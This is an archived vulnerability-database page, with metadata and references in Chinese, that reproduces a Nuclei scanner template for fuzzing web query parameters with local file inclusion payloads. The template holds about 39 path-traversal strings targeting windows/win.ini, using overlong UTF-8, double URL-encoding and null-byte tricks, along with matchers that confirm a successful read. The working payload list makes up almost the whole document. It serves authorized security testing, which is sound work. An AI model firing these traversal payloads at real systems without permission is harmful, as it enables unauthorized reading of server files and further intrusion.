---
title: 'windows-lfi-fuzz: Local File Inclusion - Windows'
cve: ''
severity: 高危
type: ''
vendor: microsoft
product: windows
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/lfi/windows-lfi-fuzz.yaml
biupoc_url: https://poc.biu.life/ti/ZbNk-FzJWmjYnlEA-sLCdeKIPwR9az6IjY6DZ2tFN2MLol2kViM9z6COvmRDN0ikxw7JmtTKXjXEe94hnJfQ0nXgfW0
references:
- https://github.com/Saitle/Yamilicious/blob/main/windows-lfi-fuzz.yaml
- https://github.com/0xKayala/fuzzing-templates/blob/main/lfi/windows-lfi-fuzz.yaml
- https://gist.github.com/korrosivesec/a339e376bae22fcfb7f858426094661e
- https://swisskyrepo.github.io/PayloadsAllTheThings/File%20Inclusion/
- https://hackviser.com/tactics/pentesting/web/lfi-rfi
- https://security.stackexchange.com/questions/211594/local-file-inclusion-post-exploitation
- https://ttp.parzival.sh/pentesting/web-applications/local-file-inclusion-lfi
- https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion
- https://github.com/projectdiscovery/nuclei/issues/5533
---

# windows-lfi-fuzz: Local File Inclusion - Windows

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZbNk-FzJWmjYnlEA-sLCdeKIPwR9az6IjY6DZ2tFN2MLol2kViM9z6COvmRDN0ikxw7JmtTKXjXEe94hnJfQ0nXgfW0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：windows
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: windows-lfi-fuzz

info:
  name: Local File Inclusion - Windows
  author: pussycat0x
  severity: high
  metadata:
    max-request: 39
  tags: lfi,windows,dast,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      win_fuzz:
        low:
          - '\WINDOWS\win.ini'
          - '../../windows/win.ini'
          - '....//....//windows/win.ini'
          - '../../../../../windows/win.ini'
          - '/..///////..////..//////windows/win.ini'
          - '/../../../../../../../../../windows/win.ini'
          - './../../../../../../../../../../windows/win.ini'
          - '..%2f..%2f..%2f..%2fwindows/win.ini'
        medium:
          - '\WINDOWS\win.ini%00'
          - '\WINNT\win.ini'
          - '\WINNT\win.ini%00'
          - 'windows/win.ini%00'
          - '/...\...\...\...\...\...\...\...\...\windows\win.ini'
          - '/.../.../.../.../.../.../.../.../.../windows/win.ini'
          - '/..../..../..../..../..../..../..../..../..../windows/win.ini'
          - '/....\....\....\....\....\....\....\....\....\windows\win.ini'
          - '\\\\..\\\\..\\\\..\\\\..\\\\..\\\\..\\\\Windows\\\\win.ini'
          - '/..0x5c..0x5c..0x5c..0x5c..0x5c..0x5c..0x5c..0x5cwindows/win.ini'
          - '/../../../../../../../../../../../../../../../../&location=Windows/win.ini'
          - '..%2f..%2f..%2f..%2f..%2fwindows/win.ini'
          - '..%2f..%2f..%2f..%2f..%2f..%2fwindows/win.ini'
          - '/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/windows/win.ini'
          - '/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/windows/win.ini%00'
          - '..%252e/.%252e/.%252e/.%252e/.%252e/.%252e/.%252e/windows/win.ini'
        high:
          - '..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fwindows/win.ini'
          - '/.%5C%5C./.%5C%5C./.%5C%5C./.%5C%5C./.%5C%5C./.%5C%5C./windows/win.ini'
          - '.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/windows/win.ini'
          - '/%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../windows/win.ini'
          - '/%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5cwindows/win.ini'
          - '/%255c%255c..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/windows/win.ini'
          - '%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5cWindows%5cwin.ini'
          - '%255c%255c..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/windows/win.ini'
          - '/%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2ewindows/win.ini/.%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/windows/win.ini'
          - '/..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fwindows\win.ini'
          - '..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5CWindows%5Cwin.ini'
          - '/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/windows/win.ini'
          - '%c0%af..%c0%af..%c0%af..%c0%af..%c0%af..%c0%af..%c0%af..%c0%af..%c0%af..%c0%af..%c0%af..%c0%af..%c0%afwindows/win.ini'
          - '%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fwindows%5Cwin.ini'

    fuzzing:
      - part: query
        type: replace # replaces existing parameter value with fuzz payload
        mode: multiple # replaces all parameters value with fuzz payload
        fuzz:
          - '{{win_fuzz}}'

    stop-at-first-match: true
    matchers:
      - type: word
        part: body
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and
# digest: 4a0a0047304502202c7451a1d8e2ce336cd69b4339d8bf006429f0251b6d195fcfeb02472188f3d5022100a1ad317fa882c654e50b3ece6492c6050dad00010369259be8ef2258e4bc4a18:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_windows-lfi-fuzz-local-file-inclusion-windows.yaml`](../../pocs/2025/2025_windows-lfi-fuzz-local-file-inclusion-windows.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/lfi/windows-lfi-fuzz.yaml
- https://github.com/Saitle/Yamilicious/blob/main/windows-lfi-fuzz.yaml
- https://github.com/0xKayala/fuzzing-templates/blob/main/lfi/windows-lfi-fuzz.yaml
- https://gist.github.com/korrosivesec/a339e376bae22fcfb7f858426094661e
- https://swisskyrepo.github.io/PayloadsAllTheThings/File%20Inclusion/
- https://hackviser.com/tactics/pentesting/web/lfi-rfi
- https://security.stackexchange.com/questions/211594/local-file-inclusion-post-exploitation
- https://ttp.parzival.sh/pentesting/web-applications/local-file-inclusion-lfi
- https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion
- https://github.com/projectdiscovery/nuclei/issues/5533
